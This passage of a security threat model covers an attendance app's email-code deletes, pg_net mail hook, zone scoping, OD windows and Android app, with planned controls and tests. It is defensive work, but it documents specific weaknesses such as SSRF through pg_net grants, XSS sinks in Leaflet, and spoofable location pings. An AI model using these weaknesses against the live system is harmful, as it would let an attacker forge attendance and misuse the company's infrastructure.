| T-155 | **A tampered Leaflet.** | Medium if open | **Planned** (OM-02). Leaflet is vendored and served from 'self', with no CDN, and `script-src` and `style-src` are unchanged. The vendored files must match hashes pinned at review, taken from the registry tarball checked against Spec O's sha512 integrity. index.html never loads it. |
| T-156 | **XSS through Leaflet.** `bindTooltip`, `bindPopup`, `setContent` and `divIcon({ html })` treat a string as HTML, and zone and person names are typed by people. | High if open | **Planned** (OM-03). Names reach Leaflet only as DOM nodes made with `el()` or as fixed strings. The tile address is the one OSM template, and there are no Google tiles. F-04 still bans every other sink. |
| T-157 | **O7: positions beyond the rule:** a supervisor sees their own, another team's, or a person who has left their team; an employee sees any. | Medium if open | **Planned** (O-09, O-10, NP-01, NP-05). Every reader goes through `position_json`, which allows HR, or the subject's current supervisor when the subject is not themself. NP-05 still fails if any function names the columns outside the gate. **Info:** visibility follows the person's current supervisor, so after a team change the new supervisor sees that person's last 90 days of positions. This is consistent with O7, but HR should know. |
| T-158 | **What the emailed code protects against.** It stops someone who holds only a borrowed or unlocked session, or a stolen session token, from deleting a zone. | Low | **Limits, accepted:** it does not help when the attacker controls the person's Google account or mailbox. For most staff the sign-in account *is* their Gmail, so a phone left unlocked with Gmail open, or a taken-over Google account, gets the code too. Deleting is soft, and switching a zone off needs no code. The code guards against the casual case, not account takeover. |
| T-159 | **`mail_take` is new anon surface.** | Low | **Decision: reusing the backup key is acceptable.** Both keys would sit in the same Script Properties of the same script, so a separate key gives no isolation: whoever reads one reads both. The backup key already reads every table, so `mail_take` adds only queued code emails, each live for at most 10 minutes. **Conditions (O-06, O-07, O-08):** the key is checked before anything else; anon only; a budget of its own, which the contract sets at 120 right-key calls an hour, so a flood can't spend the backup's (O-06 pins 120); only `to`, `subject` and `body` of unexpired rows; and it deletes what it returns. |
| T-160 | **One person spends the app's 80 emails a day.** 5 an hour lets one supervisor, or one stolen session, use all 80 in 16 hours. That blocks every zone delete until midnight and spends the owner's Gmail quota. | Low | **Closed (e3cf195; O-04, O-05).** A person gets at most 10 codes an India day, and the 11th is `rate_limited`. The count comes from `private.zone_codes`, which neither `mail_take` nor replacing a code deletes, and `night_close` keeps the whole India day. O-05 catches three planted faults: a cap of 100, counting the outbox (which `mail_take` empties), and an hourly window. O-04 now has 8 people × 10 codes reach the app's 80, after which a 9th person gets `mail_cap`. |
| T-161 | **Wrong tries are rolled back.** If `zone_delete_finish` *raises* `code_wrong`, the transaction is rolled back, the try count with it, and "5 wrong tries end it" never triggers. Guessing is then limited only by the write rate: about 300 guesses per code, about 1,500 an hour. | Medium if built so | **Mitigated in the contract** (4ebbfdc; O-02, O-11). The count is kept by returning `{error: 'code_wrong'}` or `{error: 'code_tries'}` without raising; the same holds for any refusal that must be counted. O-02 checks `tries_left` 4, 3, 2, 1, then 0, and that the right code after 5 wrong ones gets `code_expired`. O-11 checks that each wrong code spends the write budget. |
| T-162 | **Guessing the code.** | Low | **Planned** (O-02, O-04). The code has 6 digits from a strong random source; it lasts 10 minutes; 5 tries per code; 5 codes an hour and 10 a day per person (T-160); 80 a day for the app. That is at most 50 guesses a day per person, so 1 in 20,000 a day. A code is bound to one person and one zone and works once (O-01, O-02). |
| T-163 | **Codes or addresses leak:** into audit rows, the rate log, error text, the backup, or the Apps Script's log. | Medium if open | **Planned** (O-07, O-08). Only a salted hash of the code is kept. The plain code sits in the outbox until the next `mail_take`, at most about a minute. The code and mail tables have no grants and are not in `backup_tables()`. No error, audit row or other table holds a code, and no table but `profiles` holds the address. `email_hint` is masked. **Still to check at review:** CI-14 must allow the `script.send_mail` scope and `MailApp.sendEmail` only with the fields `mail_take` returns, and never a `Logger` or `console` call with a code or address. **Accepted:** a 6-digit salted hash can be reversed by anyone who can read `private`, who could delete the zone anyway. |
| T-164 | **The web app URL is a capability.** The fast path (owner, 28 Dec) has `zone_delete_start` make pg_net POST an empty body to the script's web app. The app is deployed "Execute as: Me, Who has access: Anyone", because pg_net has no Google identity. Anyone who has the URL can make the script pull and send the queued codes. | Low | **Accepted, with conditions.** A pull sends only what is already queued, each code to its own requester's address, so the URL gives no code, address or key. The URL lives only in a private, owner-only table, set with `private.set_mail_url` in the SQL Editor (OH-01). It is not in `backup_tables()`, the backup manifest or any public table (OH-01). It is never committed (CI-01), the browser never names the host (CI-14c), and the README says not to share it. pg_net keeps the URL and the script's `ok` in `net.http_request_queue` and `net._http_response`, which nobody but the owner can read (OH-04). |
| T-165 | **Internet-facing code in the owner's account.** `doPost` runs as the owner, for anyone. | Low | **Mitigated** (94f4f5a; CI-14). `doPost` takes no request and reads no input (no `postData`, `parameter`, `queryString` or `arguments`), answers the fixed text `ok`, and there is no `doGet`. Mail goes out only through MailApp, with exactly `mail_take`'s `to`, `subject` and `body` (the `script.send_mail` scope; no GmailApp). Log lines are plain literals. Any later change to `doPost` is internet-facing, and CI-14 pins it. |
| T-166 | **A flood of posts.** Each post runs `sendCodes`, which spends one UrlFetch and one of `mail_take`'s 120 calls an hour. A few hundred posts an hour hold `mail_take` at `rate_limited`, which delays codes for up to an hour, the every-minute trigger included. At 20,000 a day they spend the account's UrlFetch quota, which the nightly backup shares, so the backup fails too. | Low (Medium if the URL leaks) | **Decision: keeping the URL private is not enough on its own. Mitigated** in f9fd7ca (CI-14d). `doPost` checks a `CacheService` mark *before* `sendCodes()`: if it pulled within the last 60 seconds it returns `ok` at once, otherwise it sets the mark and pulls. A flood then spends no UrlFetch and at most 60 pulls an hour; with the trigger's 60 that is exactly the 120 budget, so the trigger always gets through. A second post within a minute waits for the trigger, at most a minute. `LockService` is not needed: two posts racing past the mark cost one extra call. Apps Script's own limit of 30 concurrent runs caps the rate further. |
| T-167 | **SSRF through the hook:** the database made to call another host. | Medium if open | **Mitigated** (5b37eb2; OH-02, OH-03). `set_mail_url` is owner-only, and refuses any signed-in caller, and is the only way in. It takes only `^https://script\.google\.com/macros/s/[A-Za-z0-9_-]{20,200}/exec$`: https, the exact host, and no port, userinfo, query, fragment, `.`, `/`, `%` or trailing newline in the ID. A refused URL keeps the old one. Only the code path posts, only to the stored URL, once per code, with an empty body and no parameters; no other RPC names `http_post`, and anon and authenticated cannot run the hook's helper. A rolled-back start posts nothing, because pg_net sends after commit. |
| T-168 | **pg_net's grants (the PUBLIC trap).** Supabase grants `net`'s functions to anon and authenticated, and Postgres grants EXECUTE on every new function to PUBLIC. Revoking from anon and authenticated alone leaves PUBLIC's grant, which every role inherits. Anyone able to call `net.http_post` can make the database fetch any URL (SSRF from Supabase's network), and `net._http_response` holds every reply. | Medium if open | **Mitigated in tests; to check on live** (OH-04). After `schema.sql`, with Supabase-style grants made *before* it ran, anon and authenticated can execute no function in `net` and can read or write no `net` table. The hook still posts, because it is SECURITY DEFINER (OH-03 runs with `net` revoked). **On live,** `net` belongs to Supabase's admin role, and a REVOKE by `postgres` takes back only grants `postgres` made. Grants made by the admin role can therefore stay, and the schema then prints `WARNING: net: anon can still reach schema net`. Two things still close the door: `net` is not in the API's exposed schemas, so no REST or GraphQL call reaches it, and no SECURITY DEFINER function of ours runs caller-chosen SQL. **Platform checklist:** after pasting `schema.sql`, look for that WARNING. Check that Settings → API → Exposed schemas lists neither `net` nor `extensions`. Paste again after pg_net is turned off and on or upgraded.
| T-169 | **Supabase behaves differently from PGlite, so a function passes every local test and fails on live.** Found live on 2026-12-30: `mail_take` failed with "DELETE requires a WHERE clause". Supabase loads pg-safeupdate for PostgREST sessions, and `with gone as (delete from private.mail_outbox returning *)` (schema.sql line 2990) has no WHERE. Every pull failed, so no code email was sent, but nothing leaked. | Medium (availability) | **Fixed in 026158e** (`where true`, the same rows as before). Its regression test is `tests/db/safeupdate.test.js`; the review is in REVIEW.md. To confirm on live after the paste: the Apps Script's log stops showing HTTP 400 from `mail_take`. **Sweep of the other live-only behaviours** (all 60 API-callable functions and every function they call, from `pg_proc` after schema.sql loads; 2026-12-30): **safeupdate:** no other DELETE or UPDATE without a WHERE can be reached from the API. The other matches are `INSERT … ON CONFLICT DO UPDATE`, which safeupdate does not check (`zone_delete_start`'s `mail_days` upsert, `set_work_rules`, `upsert_holiday`), or SQL-Editor-only code with no grant (`set_mail_url`'s `delete from private.mail_hook`, `new_backup_key`). **PostgREST read-only mode:** no API function is STABLE or IMMUTABLE while it writes (PostgREST runs those read-only), and none returns a set (db-max-rows would cut it). **Roles:** live `postgres` is not a superuser, unlike PGlite, but no table uses FORCE ROW LEVEL SECURITY, and no API code sets a role or a config value. The two `set role` matches are column updates (lines 1115 and 2716). `pg_advisory_xact_lock` (`check_rate`, `check_backup_key`) is scoped to the transaction, so it is safe with PostgREST. **statement_timeout** (Supabase's default is 3 s for anon and 8 s for authenticated): Spec O's calls are small. `zone_delete_start` does a per-person count, an upsert and a pg_net *enqueue*, with no network wait. `mail_take` reads a few rows. Already there before Spec O: `backup_page` (anon, at most 5000 rows a page, and the manifest counts every table) and `export_all` (authenticated) grow with the data; Low at 120 staff. **pg_net (line 885):** the post is queued and goes out only after commit, and an error is swallowed. On live the web app answers `POST /exec` with a 302 to `script.googleusercontent.com`, which pg_net does not follow. So `net._http_response` holds a 302 and a short HTML body, not `ok`, and `doPost` has still run. A slow `sendCodes` can pass the 10 s timeout and leave a timeout row; the minute trigger is the fallback. **Test gap:** the harness has no safeupdate, no statement_timeout, no non-superuser owner and no PostgREST read-only mode. Each needs a static test over `pg_proc`. Proposed: no DELETE or UPDATE without a WHERE (CTEs included) in any API-reachable function, followed through the call graph and not just in `mail_take`; every writing API function is VOLATILE; no API function returns a set. |

**Decision (2026-12-28; the master's reading, confirmed by security): accepted as a recorded residual risk.** Grants that `net`'s owner leaves on live are acceptable because no client can reach them:
- PostgREST, and pg_graphql, which reflects only the exposed schemas, serve `public` and `graphql_public`, never `net`.
- Only `zone_delete_start` posts, with `{}`, to the stored URL. No function of ours names `http_post` with anything a caller chose (OH-03).
- The URL is pattern-locked and owner-only (OH-02).

**Conditions, each of which reopens this as High:**
- `net` or `extensions` added to the exposed schemas. If the owner's grants include execute on `http_post`, which runs as its owner, the database becomes an open SSRF proxy.
- Any function of ours running caller-built SQL, or passing caller input to `net`.

**Live check (2026-12-28, release 852535e; schema pasted at about 16:55 IST; pg_net 0.20.4):**
- **Grants.** anon, authenticated and postgres all have `net` usage and execute on `net.http_post(text,jsonb,jsonb,jsonb,integer)`, as expected: the owner's grants that `postgres` cannot revoke.
- **Exposure.** PostgREST exposes only `public` and `graphql_public`; `Content-Profile: net` and `extensions` both return PGRST106.
- **Result.** Neither reopen condition is met, so the residual stands as accepted.
- **Still to check on live:** a real `set_mail_url`, a post, and a code email (the owner's Apps Script step). `mail_hook` has 0 rows at release.
- **Expected in `net._http_response`:** a 302 to `script.googleusercontent.com`, not `ok` (T-169). |

### 5.31 Employees see their own zones (Spec Q: `my_zones`, `js/my-zones.js`; approved by the owner on 2026-12-30; Spec P dropped and reverted)

**What changes.**
- `public.my_zones()` gives any signed-in, active person the zones where their check-in counts: exactly `private.zones_for(me)`, as `check_in` uses it. Each zone is a name, centre and radius, and the answer adds `on_od_today`.
- On the check-in screen, "Show my zones" draws those zones on Spec O's Leaflet and OpenStreetMap map, with the person's current position as a dot, plus a line of words.
- The CSP does not change.

| ID | Threat | Severity | Status |
|---|---|---|---|
| T-170 | **`my_zones` as a new door for every employee.** Could it list other people's or other teams' zones, or carry ids, creators or names, or be aimed at someone else? | Low | **Mitigated** (QZ-01, QZ-02; backend's tests/db/my_zones.test.js covers the per-role lists). It takes no argument, so it answers only for the caller. It runs as definer with an empty search_path. anon and PUBLIC cannot execute it, and a stranger or an inactive person is refused. The answer has only names, centres and radii, with no person's id, email or name and no zone id, creator or scope. It is rate-limited like every read. A team member now sees their supervisor's team zones: by design, these are the places they already work. |
| T-171 | **What OpenStreetMap learns from the check-in screen.** The tiles fetched around an employee's zones and current position, and their IP address. | Low | **Mitigated and disclosed.** Nothing is fetched before "Show my zones" is pressed: the map code is reached from the check-in screen only by a dynamic import inside the button's handler (QC-01). OSM gets the origin as referrer and no path (OM-03). The privacy notice covers it (Q5). |
| T-172 | **The live position leaving the device.** | Low | **Mitigated** (QC-01). The position is read on the device, drawn on its screen and kept nowhere: `my_zones` is called with no arguments, and `js/my-zones.js` has no fetch, beacon, socket, postMessage or storage. A tile request still reveals the rough area to OSM (T-171). |

### 5.32 Zones for chosen people, OD with a time window, half-day late cuts (Spec R; approved by the owner on 2026-12-31)

**What changes.**
- **R1, who a zone is for.**
  - `zones.scope` gains 'people', and `public.zone_people (zone_id, person_id)` holds the chosen people.
  - `upsert_zone` takes `scope` and `people`; `get_zones` carries `people` to whoever may edit the zone.
  - `private.zones_for` adds the zones chosen for the person.
- **R2, OD windows.**
  - `od_requests.from_min` and `to_min` hold the window. Only HR decides an OD, and never their own.
  - Inside the window there is no zone rule. After it, outside every zone means a check-out stamped at the OD end or later.
  - The 6:30 PM job and `night_close` close a day at the OD end when nothing was seen inside after it.
- **R3, late cuts.** These are display rules in `js/hours.js`, counted from marks and check-in times the server already holds. There is no new write path: a person cannot change their own count. The cuts are days, never money.

**Trust boundaries:**
- `upsert_zone` (a supervisor's input naming other people);
- `request_od` (times typed by anyone);
- `decide_od` (who may approve);
- `ping_location` and the evening jobs (the window rules decide when someone's day ends).

| ID | Threat | Severity | Planned control and test |
|---|---|---|---|
| T-173 | **A supervisor reaching beyond their team through `upsert_zone`.** They might choose people outside their team, make an Everyone or 'people'-for-anyone zone, change a zone's kind (team to everyone, or HR's to theirs), edit HR's zone or another supervisor's zone, or choose inactive people, duplicates or unknown ids. | High if open | Every chosen id must be active and, for a supervisor, on their own team (`supervisor_id = me`), else `forbidden`. The kind follows the zone's creator role at creation and never changes. Edit and delete rights stay as today. Unknown or duplicate ids, or an empty list, are `invalid_input`. **RZ-01**: a supervisor choosing e4 (sup2's team), `hr`, a stranger's uuid, an inactive person, or a duplicate; a supervisor sending `scope` 'everyone'; switching HR's zone to 'team'; sup editing sup2's zone; an employee calling `upsert_zone` at all. Each is refused, and nothing is written (the zone and `zone_people` are unchanged). |
| T-174 | **`zone_people` reached directly.** | High if open | RLS is on with no policies, and no table grant goes to anon or authenticated, so only definer functions reach it. **RZ-02**: anon and every role get `42501` or 0 rows on select, insert, update and delete. Catalog: RLS is on, there are no policies, and the table has no grant to anon or authenticated. C-block row: the table is in the RLS sweep. |
| T-175 | **`get_zones` leaking who a zone is for.** A list of people and the places they must be is personal data. | Medium | `people` appears only on zones the caller may edit (`can_edit`). An employee still gets `forbidden`. A supervisor sees no `people` on HR's zones. **Decision for the master:** whether a supervisor sees HR's 'people' zones at all; until decided, the test requires that such a zone carries no `people`. **RZ-03**: hr sees `people` on every 'people' zone; sup sees it on their own zones and never on HR's or sup2's; e1 is `forbidden`. |
| T-176 | **Show my zones and check-in drifting from each other, or listing others' zones.** | Medium | `my_zones`, `check_in`, `ping_location` and `check_out` all call `private.zones_for` alone. A supervisor's chosen zone counts only while the person is on that team and the supervisor is active; HR's chosen zones count always. Deleted and inactive zones never count. **RZ-04**: e1 on sup's 'people' list sees it in `my_zones` and `check_in` counts it. e2 (same team, not chosen) sees neither. After e1 moves to sup2's team, or sup is made inactive, both drop it. QZ-02 still holds: no ids or people in the `my_zones` answer. |
| T-177 | **Audit gaps on who a zone is for.** | Low | `zone_change` records the people change (ids added and removed; never names or emails, as for zones today). **RZ-05**: a list edit writes one audit row with the ids, and a no-op writes none. |
| T-178 | **Forged or oversized OD times.** Examples: from-time after to-time, a to-time after 18:30, '24:00', '9:5', negative numbers, other types, very long strings, or a whole-day request made new by leaving the times out. | Medium | `request_od` parses strict `HH:MM` (00–23, 00–59), requires `from < to <= private.auto_out_min()`, and gives `invalid_input` otherwise (never a raw cast error). New requests must carry both times; null times stay only on old rows. **RO-01**: each bad input is `invalid_input` and writes nothing. A 10 kB string is refused without a raw error. The edges 18:30 (allowed) and 18:31 (refused) are checked. |
| T-179 | **Who decides an OD.** | High if open | `decide_od` is HR only, and never for their own request. A supervisor may still ask for a team member's OD, never for anyone else's. **RO-02**: a supervisor deciding their own team's OD is `forbidden`; an employee deciding is `forbidden`; HR deciding their own is `forbidden`; HR deciding hr2's and e1's works; a supervisor asking for e4 (another team) is `forbidden`. A decided OD's times cannot be changed by any call (no update path; an approved row is frozen). |
| T-180 | **The OD-end stamp closing a day wrongly.** It could stamp before the last ON or after 18:30, close someone still inside a zone, or close inside the window. Old whole-day ODs could lose their all-day cover. | Medium | Stamp = `least(greatest(od_end, last_inside_after_window, on_at), auto_out_min)`. The day is never closed while the window is open, and old null-time ODs still cover the whole day. **RO-03**, on a pinned clock: (a) two outside pings 60 s apart after the window, stamped at the OD end; (b) an inside sighting after the end stamps then; (c) a re-ON after the OD end is stamped at `on_at`, never before; (d) pings inside the window never close; (e) the 18:30 job closes at the OD end, and closes at 18:30 if seen inside after it; (f) `night_close` does the same for a missed run; (g) a null-time OD is never closed by the window rule. |
| T-181 | **The late cut as an attack surface.** | Info | It reads server data only, and nothing new is written. A person's check-in time is the server clock (CONTRACT). No security test is needed; the tester's mutation pass covers the rule. |

**Backup and restore.** `zone_people` and the OD times must be in `scripts/backup` TABLES, and in the restore order after `zones` and `profiles`. B-02, driven by the TABLES list, covers it once the table is listed. **RB-01**: B-02 fails if `zone_people` is missing from TABLES.

### 5.33 The Android app: check-in on a locked phone (Spec S; approved by the owner on 2026-12-31; goes live after R)

**What changes.**
- A Capacitor app (`com.ippe.attendance`) shows the live site, or packed web files if the CSP trial fails.
- Google sign-in runs in the system browser and returns to the app (PKCE). The session persists on the phone.
- A foreground location service sends `ping_location` while the person is checked in.
- `check_in` takes an app marker (`p_app`). HR's tick lets a person check in on the website instead.
- A 5-minute pg_cron job closes an app day after 30 minutes with no reading.
- The APK is built and signed in GitHub Actions and published on our site.

**Trust boundaries:**
- the WebView, which runs our site with native plugins;
- the app's return address;
- the phone's storage;
- the signing key in CI;
- the server's trust in client-reported positions and markers.

| ID | Threat | Severity | Planned control and test |
|---|---|---|---|
| T-182 | **A faked app marker.** A website check-in with `p_app` forged, by someone not ticked for the website. | Low, accepted | It is accepted, because the marker only routes. S5 must then end the day: with no app readings, the 5-minute job closes it 30 minutes later at the last inside time. **Residual, recorded honestly:** a technical person can also script `ping_location` with any coordinates, today and after S. Positions are client-reported, so the app raises the bar for most people but does not prove presence. **SA-01**: `check_in` with `p_app` true from a non-ticked person works. With no ping for 30 minutes and 1 second, the job closes the day at `last_inside_at`, not before `on_at`, and marks it automatic. A website check-in without the marker from a non-ticked person gets `use_app` and writes nothing. |
| T-183 | **Mock locations.** | Medium (residual) | The app drops readings the OS flags as mock (`isFromMockProvider` / `isMock`, or the plugin's `simulated`) and never sends them. A rooted phone can defeat this. Location is client-reported (T-182), and the risk is accepted as for the website today. **SA-02** (frontend.attack): the app's ping path refuses a reading flagged mock or simulated before `rpc('ping_location')`. |
| T-184 | **The APK signing key.** It is owner-only, and never in the repo or the CI logs. | High | The keystore and its passwords live only in GitHub environment secrets (4 values), in the `android` environment, used only by the one job of `android-apk.yml`. That job runs only for a `v*` tag or a manual run, never on pull requests or branch pushes. Each secret reaches only the step that needs it: the check, the decode (keystore) and Gradle (passwords). The keystore is decoded to a runner temp file by `decode-keystore.sh` and removed (`if: always()`) before the publish step, the only step that holds the token. It is never cached, copied, dumped or uploaded as an artifact. **Decided 2026-12-31 (master's request):** the APK goes out as a GitHub Release asset, so this job alone gets `contents: write` and runs the one `gh release create` line (new tags only, no `--clobber`, no edit, no upload). This is accepted because the APK holds no secret (only the public certificate), wraps the public site, and is useless without an employee account. The owner approves the public upload. There is no `set -x` and no echo, and Gradle reads the values from env, so no password sits in `build.gradle` or `key.properties` in the repo. **SA-03**: CI-01e also refuses `.jks`, `.keystore` and `key.properties`; .gitignore covers them. CI-02 allows the 4 signing secrets only in the APK job, as step env, and no `inputs.` or ref name inside `run:`. CI-02b: the one pinned `gh release create` line is the only upload any workflow may make. CI-03: `contents: write` only in that job. CI-16 pins it all: the triggers, one job in `android`, each secret's steps, the keystore removed before the token, the token only in the publish step, no other use of the keystore file, the version script refusing anything but digits and dots, and (once `android/` lands) Gradle wrapper validation and a pinned `distributionSha256Sum`. CI-01e3 makes sure the key-file pattern finds a planted `release.jks`. Done in 5.33a; 15 planted faults in the draft, all caught. |
| T-185 | **The app's return address taken over.** Another app registers the same custom scheme and receives the OAuth code. | Medium | PKCE: the code is useless without the verifier, which never leaves the app's WebView storage. **Preferred:** an Android App Link (`https://ippe-attendance.pages.dev/auth/...`, `autoVerify`), with `/.well-known/assetlinks.json` on our site naming the signing certificate's SHA-256. Only our signed app can claim it. If a custom scheme is used, it must be unique (`com.ippe.attendance`), and Supabase's redirect list must hold the exact URL, never a wildcard. **SA-04**: the manifest has exactly one intent filter for the return address (App Link with `autoVerify`, or the package-named scheme). The page keeps `flowType: 'pkce'`. If assetlinks.json is present, it names only `com.ippe.attendance` and a SHA-256 fingerprint, never a key. |
| T-186 | **The session in localStorage on the phone.** | Medium | It lives only in the app's private WebView storage; the website keeps sessionStorage. The manifest sets `android:allowBackup="false"`, so Google's backup or `adb backup` cannot copy the tokens. WebView debugging is off in release builds, and cleartext traffic is off. A lost phone is handled by HR setting the person inactive, which stops every call at once (`private.me()`), and by Supabase revoking refresh tokens on sign-out. Hiding the HR panel in the app is not a control: an HR session is HR on any device (RLS and roles decide). **SA-05**: persistent storage is chosen only when running in the app (`Capacitor.isNativePlatform()`), and the website path still uses sessionStorage. The manifest has `allowBackup="false"`, `usesCleartextTraffic="false"` and no `debuggable`. |
| T-187 | **The plugins' Android permissions and the manifest.** | Medium | Only INTERNET, ACCESS_FINE_LOCATION and ACCESS_COARSE_LOCATION, FOREGROUND_SERVICE and FOREGROUND_SERVICE_LOCATION, POST_NOTIFICATIONS, and (if the plugin needs it) WAKE_LOCK. There is no ACCESS_BACKGROUND_LOCATION (S3 confirms it isn't needed), and no contacts, phone, SMS, storage, camera or microphone. Only the launcher activity and the return-address filter are exported; the service is not exported. Plugins must be MIT or Apache-2.0, at pinned versions. **SA-06**: an allowlist test of the app manifest's permissions and exported components, and of package.json's Capacitor plugins (names, exact versions, licences). Plugins can add permissions when the manifest is merged, so the review also reads each plugin's own manifest at the pinned version; we don't install it here. |
| T-188 | **The live-site shell and our CSP.** The remote page gets the native bridge, so an XSS on the site could start location tracking, and navigating to another origin would hand it the bridge. | High if open | `server.url` is exactly `https://ippe-attendance.pages.dev`, `allowNavigation` is empty (only that origin), and `androidScheme` is https. External links open in the system browser. The CSP is unchanged: it is the containment, because connect-src allows only self and Supabase, so injected code cannot send data elsewhere. If the trial needs any CSP change (for example `capacitor://` or inline), security decides first; otherwise the packed-files fallback applies. **SA-07**: `capacitor.config` pins `server.url` to our origin with no wildcard, no `cleartext` and no `allowNavigation` entries. OP-style CSP tests stay green; F-07 still has no 'unsafe-inline' or 'unsafe-eval'. |
| T-189 | **The 30-minute job closing someone wrongly.** Wrong closes could hit WFH people, a day inside an OD or permission window, people with no zones, people ticked for the website, website check-ins, or a person whose last reading was rough. | Medium | The job closes only days whose check-in came from the app (a stored source) and which are ON, past 30 minutes since the last reading of any kind, outside every window, with zones that apply, for a person not WFH and not ticked. The stamp is `greatest(last_inside_at, on_at)`, never after now or 18:30. It takes a row lock against a concurrent ping, is idempotent, and is safe to run twice. Any reading counts as life, rough ones included. **SA-08**, on a pinned clock: each exempt case stays ON past 30 minutes; the app case closes at the right stamp; a rough reading at minute 29 keeps it ON; running twice changes nothing; a re-ON after a gap works and the gap is not counted; the job is not callable by anon or authenticated, and runs only from pg_cron (as `night_close`). |
| T-190 | **The new outside rule** (two readings at least 3 minutes apart, each outside by more than its error). | Low | A person can inflate `p_accuracy` up to 150 m to stay "not outside" within radius + 150 m; over 150 m the reading is rough and judges nothing. That is bounded by `max_accuracy`, and the same as today's `location_unclear` bound. **SA-09**: a ping with accuracy 150 at radius + 140 m does not count as outside; at radius + 160 m with accuracy 10, twice 3 minutes apart, it checks out; two readings 2 minutes 59 seconds apart do not. |
| T-191 | **HR's "may check in on the website" tick.** | Medium | Only HR may set it, never on themselves (as with HR's other self-rules), and it is audited. **SA-10**: a supervisor or employee setting it is `forbidden`; HR setting their own tick is `forbidden`; HR setting another person's tick writes one audit row. |
| T-192 | **APK distribution and updates.** | Low | The APK comes only from our own origin over HTTPS. The help page shows the signing certificate's SHA-256, and Android refuses an update signed by another key. The version check only opens our download page; the app never downloads or installs an APK by itself. **SA-11**: the update code opens only `https://ippe-attendance.pages.dev/` paths, and there is no REQUEST_INSTALL_PACKAGES permission (part of SA-06). |

**Privacy (S7).** The notice gains the Android lines: location every few minutes while checked in, also when locked, with a notification; nothing while checked out; positions kept as today. Security writes it when the app lands.

## 6. Platform settings checklist (owner and devops)

| Where | Value | Status |
|---|---|---|
| Auth, Sign In / Providers | Google on. Email off. Phone off. | README Step 3 |
| Auth, Anonymous sign-ins | Off | Add to README |
| Auth, Manual linking | Off (the default) | Add to README |
| Auth, URL configuration | Exact Site URL and Redirect URLs, no wildcards | README Step 4 |
| Google OAuth client | Only redirect URI is the Supabase callback | README Step 2 |
| API settings, Exposed schemas | `public`, `graphql_public`. Never `private`. | Add to README |
| Advisors, Security Advisor | No errors after each schema deploy | Add to README |
| Accounts | 2FA on Supabase and GitHub. Google 2-Step Verification on HR accounts. | Add to README |
| GitHub environment `production` | Required reviewer, `main` only | README Step 8: make the reviewer required |
| GitHub branch protection | Pull request and CI required | README Step 9 |
| GitHub environment `android` (Spec S) | Deployment branches and tags: `main` and `v*` tags only; the four ANDROID_* secrets as environment secrets; tag protection on `v*` (only the owner may push one) | docs/android-app-setup.md |
| `db-deploy.yml` | `psql --single-transaction -q -v VERBOSITY=terse` | G-15, G-16 |
| GitHub, Code security | Secret scanning and push protection on | Add to README |
| Logs Explorer (API edge and Postgres) | After one refused check-in, search for the latitude that was sent: no hit (T-78) | Owner, once at step B go-live |
| SQL Editor, after pasting `schema.sql` (and after pg_net is turned off and on, or upgraded) | No `WARNING: net: … can still reach schema net` in the output; if there is one, report it (T-168) | Owner, each paste |
| Settings → API → Exposed schemas | Neither `net` nor `extensions` is listed (T-168) | Owner, once at Spec O release |
| Apps Script web app URL | Deployed as Me / Anyone; the URL is set only with `private.set_mail_url` and kept out of chats, documents and the repo (T-164) | Owner, at Spec O release |
| GitHub, Actions settings | Default workflow permissions read-only; Actions may not approve PRs; approval required for all outside collaborators | Add to README |

## 7. Contract gaps (for the master)

| # | Sev | Gap | Proposed fix |
|---|---|---|---|
| G-1 | High | Section 6, `link_profile` trusts the JWT `email` claim, which users can change (T-10). `schema.sql` follows the text, so it inherits the hole. | Keep the provider check. Match the profile email against `auth.identities` (provider `google`, `email_verified` true) with the query in T-10. Tester: add `auth.identities (id, user_id, provider, identity_data jsonb)` to `supabase-shim.sql` and give `addUser` a Google identity. README: Anonymous sign-ins off, Manual linking off. |
| G-2 | Low | Section 5 says only "INSERT/UPDATE/DELETE revoked". Supabase defaults are wider (SELECT for anon, TRUNCATE, sequences, EXECUTE through PUBLIC). `schema.sql` and the tests already do it right. | Write the rule from T-07 into the contract so it stays: revoke all from public, anon and authenticated on tables, sequences and functions in `public` and `private`, then grant back the list. |
| G-3 | Medium | Supervisors may write any date within today ± 366 days: they can mint comp-off days on past Sundays and rewrite a year of team history (T-32). | Decide: supervisors write only from today − N to today (N = 7?), in the company's time zone, not UTC. HR keeps ± 366. Or accept, relying on the audit log. |
| G-4 | Low | The `last_hr` guard needs serialization (T-14). `schema.sql` already locks the HR rows. | Contract: "`set_active` and `set_role` lock the active HR rows (`for update`) before counting." README: recovery steps if every HR is locked out. |
| G-5 | Medium | Rate limits are ambiguous and racy (T-17). Today it is per user and per RPC, with no lock. | Decide one bucket for all write RPCs and one for reads, per user. Take `pg_advisory_xact_lock(hashtext(auth.uid()::text))` before counting. State that failed calls are not counted (accepted). |
| G-6 | Medium | Audit content is unspecified (T-15, T-16). | `changed_by` always comes from `auth.uid()`, deletes included, and is never taken from row data. Values per action: `role_change` old and new role; `team_change` old and new supervisor id; `profile_change` the changed fields, including email old and new; `active_change` old and new; `code_change` old and new row; `link` the auth uid and the Google email. |
| G-7 | Medium | The section 11 CSP allows all of jsDelivr and all `*.supabase.co` projects (T-23 to T-25). | `default-src 'self'; script-src 'self' https://cdn.jsdelivr.net/npm/@supabase/; connect-src https://<project-ref>.supabase.co; img-src 'self' data:; style-src 'self'; base-uri 'none'; object-src 'none'; form-action 'none'; require-trusted-types-for 'script'`. Frontend checks the network panel and adds any other jsDelivr path the `+esm` bundle loads. Trusted Types is enforced at least in Chromium browsers (Chrome, Edge, most Android phones); browsers without it ignore the directive. Add a frame-buster. Optional: vendor supabase-js into `js/vendor/` and use `script-src 'self'`. |
| G-8 | Medium | Auth client options are unspecified (T-26 to T-28). | `createClient(url, key, { auth: { flowType: 'pkce' } })`. `redirectTo` is a constant (the page's own URL). Never render URL parameters. Sign out calls `auth.signOut()`. Decide localStorage (default, stays signed in) or `sessionStorage` (signed out when the tab closes, better for shared site phones). |
| G-9 | Low | Bad shapes leak raw Postgres errors: a non-array `p_rows`, a non-uuid id, the same employee twice in one `save_day` (Postgres says "ON CONFLICT DO UPDATE command cannot affect row a second time"), a bad role value. | Map them to `invalid_input`. A non-existent id raises the same `forbidden` as an invisible one. The UI shows the generic text for unknown errors. |
| G-10 | Low | Visibility edge cases are implicit. | State that a demoted supervisor's links are ignored in RLS as well as in RPCs, and that supervisors can read deactivated team members (the tester already asserts this). |
| G-11 | Low | "Column `user_id` may be hidden" is undecided (T-29). | Decide. If hidden, use a column grant, and the frontend must list columns, because `select('*')` fails with column grants. |
